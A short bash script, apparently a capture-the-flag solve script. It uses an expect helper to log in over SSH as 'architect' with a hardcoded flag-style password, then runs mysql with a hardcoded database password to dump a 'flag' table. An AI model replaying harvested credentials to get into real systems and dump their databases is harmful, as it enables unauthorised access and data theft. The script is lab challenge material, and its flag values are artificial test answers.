#!/usr/bin/env bash
set -euo pipefail
nonce=${1:?nonce required}
attempt_dir=$(cd "$(dirname "$0")" && pwd)
expect_runner="$attempt_dir/ssh_recon.exp"
password='FLAG-232f99b4178bdc7fef7eb1f0f78831f9'

"$expect_runner" 10152 architect "$password" "printf 'NONCE:%s\n' '$nonce'; mysql -h 127.0.0.1 -u arch -pasdftgTst5sdf6309sdsdff9lsdftz -NBe 'use arch; select * from flag;' 2>/dev/null"
